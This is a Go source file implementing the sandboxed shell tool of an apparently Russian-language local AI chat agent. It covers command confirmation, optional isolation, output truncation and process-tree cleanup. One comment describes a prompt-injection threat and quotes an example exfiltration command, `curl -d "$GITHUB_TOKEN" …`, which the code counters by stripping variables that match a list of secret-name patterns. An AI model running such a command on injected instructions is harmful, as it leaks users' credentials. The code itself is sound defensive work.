package tools

import (
	"context"
	"errors"
	"fmt"
	"github.com/Cyber-Watcher/ollchat/internal/textx"
	"io"
	"os"
	"os/exec"
	"strings"
	"time"
	"unicode/utf8"

	"github.com/Cyber-Watcher/ollchat/internal/ollama"
	"github.com/Cyber-Watcher/ollchat/internal/permissions"
)

type bashTool struct{ opts Options }

func (t *bashTool) Name() string { return NameBash }

func (t *bashTool) Spec() ollama.Tool {
	return ollama.Tool{Type: "function", Function: ollama.ToolSpec{
		Name: NameBash,
		Description: "Выполняет команду в рабочем каталоге и возвращает её вывод. " +
			"Опасные команды запрещены настройками, остальные требуют подтверждения пользователя.",
		Parameters: ollama.ToolParams{
			Type: "object",
			Properties: map[string]ollama.ToolProp{
				"command": {Type: "string", Description: "Командная строка целиком, например: go test ./..."},
				"timeout": {Type: "integer", Description: "Предельное время выполнения в секундах"},
			},
			Required: []string{"command"},
		},
	}}
}

func (t *bashTool) Plan(args map[string]any) (*Plan, error) {
	cmd, err := requireText(args, "command")
	if err != nil {
		return nil, err
	}
	cmd = strings.TrimSpace(cmd)
	if err := refuseToolAsCommand(cmd, t.opts.CanViewImages); err != nil {
		return nil, err
	}

	timeout := t.opts.BashTimeout
	if sec := argInt(args, "timeout", 0); sec > 0 {
		timeout = time.Duration(sec) * time.Second
	}

	preview := cmd
	if permissions.IsCompound(cmd) {
		preview = cmd + "\n\n(составная команда — будет выполнена через оболочку sh)"
	}

	return &Plan{
		Tool:    NameBash,
		Req:     permissions.Request{Kind: permissions.KindBash, Target: cmd, Tool: NameBash},
		Title:   fmt.Sprintf("%s(%s)", NameBash, textx.ShortenOneLine(cmd, 70)),
		Preview: preview,
		Run: func(ctx context.Context) (string, error) {
			return runCommand(ctx, cmd, t.opts, timeout)
		},
	}, nil
}

// Сколько ждать завершения после сигнала и сколько — дочитывания вывода.
const (
	killGrace = 2 * time.Second
	readGrace = 500 * time.Millisecond
)

// runCommand выполняет команду в корне песочницы.
//
// Простая команда запускается напрямую, без оболочки: так подстановки и
// перенаправления не могут появиться неожиданно. Составная команда требует
// оболочки; запреты проверены по каждой её части ещё до запуска.
// С включённой изоляцией (Options.Isolation) та же строка запуска уходит
// в bubblewrap, а не найти или не запустить его — отказ, а не запуск без неё.
//
// Функция обязана возвращать управление всегда: по завершении команды,
// по таймауту или по отмене. Наивная реализация через exec.CommandContext
// и cmd.Run() этого не обеспечивает — подробности в комментарии к waitOrKill.
func runCommand(ctx context.Context, command string, opts Options, timeout time.Duration) (string, error) {
	ctx, cancel := context.WithTimeout(ctx, timeout)
	defer cancel()

	isolated := opts.Isolation.Kind != ""
	var argv []string
	if permissions.IsCompound(command) {
		sh := "sh"
		if isolated {
			sh = "/bin/sh"
		}
		argv = []string{sh, "-c", command}
	} else {
		// Разбивка та же, что у сверки с запретами: проверяется ровно то,
		// что запустится.
		words, err := permissions.SplitWords(command)
		if err != nil {
			return "", err
		}
		if len(words) == 0 {
			return "", errors.New("пустая команда")
		}
		bin, err := exec.LookPath(words[0])
		if err != nil {
			return "", fmt.Errorf("команда %q не найдена: %w", words[0], err)
		}
		argv = append([]string{bin}, words[1:]...)
	}
	env := append(commandEnv(os.Environ()),
		"TERM=dumb",
		"GIT_PAGER=cat",
		"PAGER=cat",
		"OLLCHAT=1",
	)
	if isolated {
		var err error
		if argv, err = isolate(opts.Isolation, opts.Sandbox.RealRoot(), argv); err != nil {
			return "", err
		}
		// /tmp внутри изоляции свой и пустой: TMPDIR, указывающий на
		// каталог снаружи, вёл бы в никуда.
		env = append(env, "TMPDIR=/tmp")
	}

	cmd := exec.Command(argv[0], argv[1:]...)
	cmd.Dir = opts.Sandbox.Root()
	// Окружение наследуется: без PATH и HOME большинство инструментов разработки
	// не работает. Отключаем интерактивность и снимаем секреты (commandEnv).
	cmd.Env = env
	cmd.Stdin = nil
	setProcessGroup(cmd)

	// Вывод собираем через собственный канал из *os.File. Это принципиально:
	// когда Stdout — это bytes.Buffer, пакет exec заводит горутину копирования
	// и ждёт её в Wait(). Горутина не завершится, пока канал открыт хоть у
	// одного потомка, и Wait() зависает навсегда. Передавая *os.File, мы отдаём
	// дескриптор напрямую и ничего не ждём.
	pr, pw, err := os.Pipe()
	if err != nil {
		return "", fmt.Errorf("создание канала вывода: %w", err)
	}
	cmd.Stdout = pw
	cmd.Stderr = pw

	start := time.Now()
	if err := cmd.Start(); err != nil {
		pr.Close()
		pw.Close()
		return "", err
	}
	// Свою копию записывающего конца закрываем сразу, иначе не увидим конец файла.
	pw.Close()
	// Читающий конец закрывается в любом случае: на обычном пути — здесь,
	// на пути с выжившим потомком — раньше, чтобы снять горутину чтения.
	// Повторное закрытие безопасно, ошибка от него ничего не значит.
	defer func() { _ = pr.Close() }()

	outCh := make(chan string, 1)
	go func() {
		// Читаем до конца, а не «сколько покажем»: брошенная труба останавливает
		// команду на записи, и она висит до таймаута (этап 136, Б1). Лишнее не
		// копится — headTail держит начало и конец.
		buf := newHeadTail(opts.MaxOutputKB * 1024)
		_, _ = io.Copy(buf, pr)
		outCh <- buf.String()
	}()

	runErr, killed := waitOrKill(ctx, cmd)
	elapsed := time.Since(start)

	// Сперва ждём горутину чтения и только потом закрываем читающий конец.
	//
	// **Гонка, пойманная 05.09.2026 на второй машине** (4 ядра, шла сборка):
	// раньше `pr.Close()` стоял перед ожиданием, и если горутину чтения ещё
	// ни разу не поставили на процессор, `io.Copy` получал «file already
	// closed» и отдавал пустой буфер. Наружу это выглядело как успешная
	// команда без вывода: «Код возврата: 0 … (команда не вывела ничего)» —
	// то есть молчаливая потеря результата. На двенадцати ядрах не
	// воспроизводилось: горутина всегда успевала первой.
	//
	// Закрывать `pr` всё равно надо: выживший потомок держит пишущий конец,
	// и без закрытия чтение висит вечно — ради этого закрытие и появилось.
	// Поэтому порядок такой: ждём `readGrace` (обычному пути хватает,
	// EOF приходит сразу после выхода потомка), и только по истечении
	// закрываем конец и забираем, что успело прочитаться.
	var text string
	select {
	case text = <-outCh:
	case <-time.After(readGrace):
		_ = pr.Close() // снимает горутину чтения, дальше она отдаёт буфер сама
		select {
		case text = <-outCh:
		case <-time.After(readGrace):
			text = "(вывод не удалось дочитать: команда оставила после себя работающие процессы)"
		}
	}

	// text уже уложен в предел (headTail): второй раз его не режут — повторная
	// обрезка «только начало» отняла бы конец с причиной.
	if killed {
		if errors.Is(ctx.Err(), context.DeadlineExceeded) {
			return text, fmt.Errorf(
				"команда прервана по таймауту %s (дерево процессов снято). %s", timeout, OutcomeUnknownNote)
		}
		return text, fmt.Errorf("выполнение прервано пользователем (дерево процессов снято)")
	}

	var header string
	if runErr != nil {
		var ee *exec.ExitError
		if errors.As(runErr, &ee) {
			if isolated && bwrapFailed(ee.ExitCode(), text) {
				return text, fmt.Errorf("bwrap не смог запустить команду в изоляции, "+
					"она не выполнялась (без изоляции команды не запускаются): %s",
					strings.TrimSpace(strings.SplitN(text, "\n", 2)[0]))
			}
			header = fmt.Sprintf("Код возврата: %d (за %s)\n\n", ee.ExitCode(), elapsed.Round(time.Millisecond))
		} else {
			return text, runErr
		}
	} else {
		header = fmt.Sprintf("Код возврата: 0 (за %s)\n\n", elapsed.Round(time.Millisecond))
	}

	if strings.TrimSpace(text) == "" {
		text = "(команда не вывела ничего)"
	}
	return header + text, nil
}

// headTail принимает весь вывод команды, а держит в памяти только начало и
// конец: причина сбоя у сборки и тестов обычно последней строкой (этап 136, Б1;
// «saves the full output to a temp file, and gives the model a preview plus the
// path», «Harness Patterns for Agentic AI», 2026, разд. 4).
type headTail struct {
	head, tail       []byte
	headMax, tailMax int
	total            int
}

// newHeadTail делит предел пополам между началом и концом; limit ≤ 0 — без
// обрезки, как у Truncate.
func newHeadTail(limit int) *headTail {
	return &headTail{headMax: limit / 2, tailMax: limit - limit/2}
}

func (h *headTail) Write(p []byte) (int, error) {
	n := len(p)
	h.total += n
	if h.headMax <= 0 {
		h.head = append(h.head, p...)
		return n, nil
	}
	if free := h.headMax - len(h.head); free > 0 {
		free = min(free, len(p))
		h.head = append(h.head, p[:free]...)
		p = p[free:]
	}
	h.tail = append(h.tail, p...)
	// Сдвиг не на каждый кусок, а когда хвост вырос вдвое.
	if len(h.tail) > 2*h.tailMax {
		h.tail = append(h.tail[:0], h.tail[len(h.tail)-h.tailMax:]...)
	}
	return n, nil
}

// String — вывод целиком, если он уложился в предел; иначе начало, пометка с
// настоящим размером и конец. Разрезы — по границам символов UTF-8.
func (h *headTail) String() string {
	if h.headMax <= 0 || h.total <= h.headMax+h.tailMax {
		return string(h.head) + string(h.tail)
	}
	head, tail := h.head, h.tail[max(0, len(h.tail)-h.tailMax):]
	for len(head) > 0 {
		if r, size := utf8.DecodeLastRune(head); r != utf8.RuneError || size > 1 {
			break
		}
		head = head[:len(head)-1]
	}
	for len(tail) > 0 && !utf8.RuneStart(tail[0]) {
		tail = tail[1:]
	}
	return fmt.Sprintf("%s\n\n[вывод обрезан: пропущена середина, показано %d из %d байт]\n\n%s",
		head, len(head)+len(tail), h.total, tail)
}

// secretMarks — части имён переменных окружения, по которым видно секрет.
var secretMarks = []string{"TOKEN", "SECRET", "PASSWORD", "PASSWD", "PASSPHRASE",
	"API_KEY", "APIKEY", "ACCESS_KEY", "PRIVATE_KEY", "CREDENTIAL"}

// commandEnv — окружение для команд модели без секретов.
//
// **Почему.** Команду выбирает модель, а модель читает чужой текст: страницу
// из сети, документ, выдачу поиска. Раньше команды наследовали всё окружение
// ollchat — ключи API, токены (в том числе OLLMCP_TOKEN службы), учётные
// данные облака, — и внедрённой инструкции хватало одного `env` или
// `curl -d "$GITHUB_TOKEN" …`, чтобы унести их наружу.
//
// Белый список здесь не годится: инструментам разработки нужны десятки
// переменных (PATH, HOME, LANG, GOPATH, прокси, настройки сборки), и он
// ломал бы их молча. Снимаются переменные, имя которых выдаёт секрет,
// без учёта регистра, и всё облачное AWS_*; остальное проходит как было.
func commandEnv(environ []string) []string {
	out := make([]string, 0, len(environ))
	for _, kv := range environ {
		name, _, _ := strings.Cut(kv, "=")
		if !secretName(name) {
			out = append(out, kv)
		}
	}
	return out
}

func secretName(name string) bool {
	up := strings.ToUpper(name)
	if up == "OLLMCP_TOKEN" || strings.HasPrefix(up, "AWS_") {
		return true
	}
	for _, m := range secretMarks {
		if strings.Contains(up, m) {
			return true
		}
	}
	return false
}

// waitOrKill ждёт завершения команды, а по отмене или таймауту снимает всё
// дерево процессов и возвращает управление в любом случае.
//
// Здесь два подвоха, на которых приложение уже обжигалось:
//
//   - exec.CommandContext убивает только саму команду, но не порождённых ею
//     потомков. Поэтому группу процессов снимаем сами.
//   - даже после сигнала Wait() может не вернуться сразу, поэтому у ожидания
//     есть предел: не дождавшись, добиваем принудительно и уходим.
func waitOrKill(ctx context.Context, cmd *exec.Cmd) (err error, killed bool) {
	waitCh := make(chan error, 1)
	go func() { waitCh <- cmd.Wait() }()

	select {
	case err := <-waitCh:
		return err, false
	case <-ctx.Done():
	}

	killProcessGroup(cmd, false) // сначала мягко
	select {
	case <-waitCh:
		return nil, true
	case <-time.After(killGrace):
	}

	killProcessGroup(cmd, true) // затем принудительно
	select {
	case <-waitCh:
	case <-time.After(killGrace):
		// Процесс не снимается (например, застрял в системном вызове).
		// Дальше ждать нельзя: интерфейс не должен оставаться заблокированным.
	}
	return nil, true
}

// refuseToolAsCommand отклоняет попытку запустить инструмент приложения через
// оболочку: имя инструмента — не программа, и такой команды в системе нет.
//
// Случай живой. Подсказка к документу звала посмотреть картинку инструментом
// view_image, а в agent.tools того сеанса его не было — конфиг остался от
// прежней версии. Модель поступила буквально: раз инструмента среди доступных
// нет, значит это программа, — и попросила подтверждение на «bash view_image …».
// Без отказа здесь она получила бы «command not found» и пошла бы искать,
// что же установить.
func refuseToolAsCommand(cmd string, canViewImages bool) error {
	fields := strings.Fields(cmd)
	if len(fields) == 0 {
		return errors.New("пустая команда")
	}
	name := fields[0]
	known := false
	for _, n := range AllNames() {
		if n == name {
			known = true
			break
		}
	}
	if !known {
		return nil
	}
	// Часть имён совпадает с настоящими программами: grep и bash есть в любой
	// системе, и запрещать их — значит ломать обычную работу. Проверяем не имя,
	// а факт: если такая программа существует, запуск законен.
	if _, err := exec.LookPath(name); err == nil {
		return nil
	}
	if name == NameViewImage && !canViewImages {
		return fmt.Errorf("%s — инструмент приложения, а не программа, и в этом сеансе он "+
			"выключен настройкой agent.tools. Через оболочку его не запустить, и распознавать "+
			"картинку нечем: внешние средства для этого не нужны и не помогут. Скажите об этом "+
			"пользователю — картинку он может приложить сам командой /addimg, "+
			"а включить показ — добавив %q в agent.tools", NameViewImage, NameViewImage)
	}
	return fmt.Errorf("%s — инструмент приложения, а не программа: такой команды в системе нет. "+
		"Вызовите его как инструмент, с его собственными параметрами, а не через %s", name, NameBash)
}
